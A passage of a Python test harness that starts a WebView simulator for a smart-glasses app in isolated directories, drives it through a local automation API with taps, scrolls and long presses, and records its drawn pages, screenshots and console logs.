        url = page_url + "/?" + urllib.parse.urlencode({"trace": self.id, **params})
        # A home of its own: the WebView's storage must not carry one test's settings into the next.
        self.home = Path(run.tmp) / ("sim-" + secrets.token_hex(4))
        self.home.mkdir()
        # No session bus: with one in reach, WebKitGTK asks the desktop portal for its settings, the
        # portal's GTK backend dies without a display, and the simulator waits 25 s for the timeout
        # before its first page. The runtime directory is the simulator's own, so no bus is found there.
        runtime = self.home / "run"
        runtime.mkdir(mode=0o700)
        env = {**os.environ, "DISPLAY": run.display, "WEBKIT_DISABLE_COMPOSITING_MODE": "1",
               "WEBKIT_DISABLE_DMABUF_RENDERER": "1", "LIBGL_ALWAYS_SOFTWARE": "1", "HOME": str(self.home),
               "XDG_DATA_HOME": str(self.home / "data"), "XDG_CACHE_HOME": str(self.home / "cache"),
               "XDG_CONFIG_HOME": str(self.home / "config"), "XDG_RUNTIME_DIR": str(runtime),
               "DBUS_SESSION_BUS_ADDRESS": "unix:path=" + str(runtime / "no-bus")}
        self.proc = subprocess.Popen([str(SIM), url, "--automation-port", str(self.port)], stdout=self.out,
                                     stderr=subprocess.STDOUT, env=env)
        wait_for("simulator", self.alive, 40, 0.5)
        wait_for("first page", lambda: len(self.trace()) > 0, 20, 0.3)

    def alive(self):
        try:
            return self.api("GET", "/api/ping") == b"pong"
        except OSError:
            return False

    def api(self, method, path, body=None):
        req = urllib.request.Request(self.base + path, data=json.dumps(body).encode() if body else None, method=method)
        if body:
            req.add_header("Content-Type", "application/json")
        with urllib.request.urlopen(req, timeout=10) as r:
            return r.read()

    def console(self):
        since = self.entries[-1]["id"] + 1 if self.entries else 0
        try:
            d = json.loads(self.api("GET", f"/api/console?since_id={since}"))
        except OSError:
            return self.entries
        self.entries += d.get("entries", [])
        return self.entries

    def trace(self):
        """Every page the app drew, oldest first, as the app posted them to the harness.
        The simulator's own console drops lines under load, so it is read only for errors."""
        return self.static.pages(self.id)

    def timed(self):
        """Every page with the time it reached the harness, oldest first: (at, page)."""
        return self.static.timed(self.id)

    def last(self):
        t = self.trace()
        check(t, "the app drew nothing")
        return t[-1]

    def expect(self, pred, what, timeout=25):
        """Waits for a drawn page the predicate accepts, newest first, and returns it."""
        found = []

        def seen():
            for p in reversed(self.trace()[self.mark:]):
                if pred(p):
                    found.append(p)
                    return True
            return False
        try:
            wait_for(what, seen, timeout, 0.3)
        except AssertionError:
            last = self.trace()[-1:]
            raise Failure(f"{what}: no page matched; last: {json.dumps(last)[:600]}")
        return found[0]

    def head(self, text, what=None, timeout=25):
        """A page that says the text somewhere: the hint or a block."""
        return self.expect(lambda p: text in words(p), what or f"a page saying {text!r}", timeout)

    def block(self, name, page=None):
        """The lines of the named block on the page (the last one by default), or None."""
        page = page or self.last()
        for b in page["blocks"]:
            if b.get("name") == name:
                # A pane page with nothing to say under the pane draws its newest line where the hint's box
                # would be, without the box: the body is the block's lines and that one.
                if name == "body" and page.get("hintBare"):
                    return b["lines"] + [page["hint"]]
                return b["lines"]
        return None

    def state(self):
        s = self.block("state")
        return s[0] if s else ""

    def lit(self):
        """How much of the glasses is lit, 0 to 1, from a screenshot."""
        path = Path(self.run.tmp) / f"lit-{secrets.token_hex(3)}.png"
        path.write_bytes(self.api("GET", "/api/screenshot/glasses"))
        out = subprocess.run(["identify", "-format", "%[fx:mean]", str(path)], capture_output=True, text=True)
        path.unlink(missing_ok=True)
        return float(out.stdout.strip() or 0)

    def lines(self):
        """The lines of pane text on screen now."""
        return self.block("body") or []

    def input(self, action, wait=0.8):
        self.mark = len(self.trace())
        self.api("POST", "/api/input", {"action": action})
        time.sleep(wait)

    def scroll(self, direction, wait=1.0):
        """One scroll on a page without a list. The simulator reports one scroll per two ticks there,
        but which tick is the second depends on what came before, so a tick that drew nothing new
        within a moment is followed by another. The app draws the page again after every read of the
        panes, the same page when nothing moved, so only a page unlike the last counts as drawn."""
        trace = self.trace()
        self.mark = len(trace)
        before = trace[-1] if trace else None

        def drawn():
            return any(p != before for p in self.trace()[self.mark:])
        for _ in range(3):
            self.api("POST", "/api/input", {"action": direction})
            end = time.time() + 1.0
            while time.time() < end and not drawn():
                time.sleep(0.1)
            if drawn():
                break
        time.sleep(wait)

    def tap(self, wait=1.0):
        """A tap, and a second one when the first drew nothing within a moment: the firmware drops
        an input that arrives while a rebuild is being applied, and so does the simulator."""
        self.mark = len(self.trace())
        self.api("POST", "/api/input", {"action": "click"})
        end = time.time() + 1.5
        while time.time() < end and len(self.trace()) == self.mark:
            time.sleep(0.1)
        if len(self.trace()) == self.mark:
            self.api("POST", "/api/input", {"action": "click"})
        time.sleep(wait)

    def back(self, wait=1.0):
        self.input("double_click", wait)

    def choose(self, index, wait=1.0):
        """Moves the list highlight from the top to the index-th row and taps it."""
        for _ in range(index):
            self.api("POST", "/api/input", {"action": "down"})
            time.sleep(0.3)
        self.tap(wait)

    def cursor(self, page=None):
        """The pane list's cursor: the index of the row with the mark, in the rows block named by its window start."""
        page = page or self.last()
        for b in page["blocks"]:
            if b.get("name", "").startswith("rows"):
                for i, line in enumerate(b["lines"]):
                    if line.startswith("> "):
                        return int(b["name"][4:]) + i
        return 0

    def real(self, index):
        """The row the index-th row without host lines is: with one host its line sits right after the inbox and
        messages rows, so every pane row is one further down. Tests of several hosts move by every row."""
        for b in self.last()["blocks"]:
            if b.get("name", "").startswith("rows"):
                start = int(b["name"][4:])
                lines = [l[2:] for l in b["lines"]]
                special = 0
                for i, l in enumerate(lines):
                    if start + i != i:
                        break
                    if l.startswith("◆ inbox") or l.startswith("» messages") or l.startswith("» desk"):
                        special = i + 1
                    else:
                        break
                return index if index < special else index + 1
        return index

    def move(self, index, every=False):
        """Scrolls the pane list's cursor to the index-th row (counted without host lines, or with every row), one drawn page per tick."""
        target = index if every else self.real(index)
        for _ in range(40):
            at = self.cursor()
            if at == target:
                return
            self.scroll("down" if target > at else "up", 0.3)
        check(self.cursor() == target, f"the cursor is on row {self.cursor()}, not {target}")

    def pick(self, index, wait=1.0):
        """Moves the pane list's cursor to the index-th row and taps it."""
        self.move(index)
        self.tap(wait)

    def hold(self, index, wait=1.0):
        """Moves the pane list's cursor to the index-th row and holds it: a long press and its release."""
        self.move(index)
        self.mark = len(self.trace())
        self.api("POST", "/api/input", {"action": "long_press"})
        time.sleep(0.4)
        self.api("POST", "/api/input", {"action": "long_press_release"})
        time.sleep(wait)

    def menu(self, index, wait=1.5):
        """Opens the OS menu and picks its index-th entry."""
        self.api("POST", "/api/input", {"action": "context_menu"})
        time.sleep(1.0)
        for _ in range(index):
            self.api("POST", "/api/input", {"action": "down"})
            time.sleep(0.3)
        self.tap(wait)

    def shot(self, name):
        self.step += 1
        path = self.shots / f"{self.step:02d}-{name}.png"
        time.sleep(0.6)  # the trace runs ahead of the glasses by a rebuild and its pictures
        try:
            path.write_bytes(self.api("GET", "/api/screenshot/glasses"))
            self.run.add_shot(self.test, path)
        except OSError:
            pass
        return path

    def web(self, name):
        self.step += 1
        path = self.shots / f"{self.step:02d}-{name}-phone.png"
        try:
            path.write_bytes(self.api("GET", "/api/screenshot/webview"))
            self.run.add_shot(self.test, path)
        except OSError:
            pass

    def close(self):
        try:
            entries = self.console()
            # Appended: a test that restarts the app opens a second simulator, whose log follows the first's.
            with open(self.run.logs(self.test) / "console.log", "a") as f:
                for e in entries:
                    f.write(f"{e['id']} {e['level']} {e['message']}\n")
            with open(self.run.logs(self.test) / "trace.log", "a") as f:
                for p in self.trace():
                    f.write(json.dumps(p, ensure_ascii=False) + "\n")
        except Exception:
            pass
        self.proc.terminate()
        try:
            self.proc.wait(5)
        except subprocess.TimeoutExpired:
            self.proc.kill()
        self.out.close()
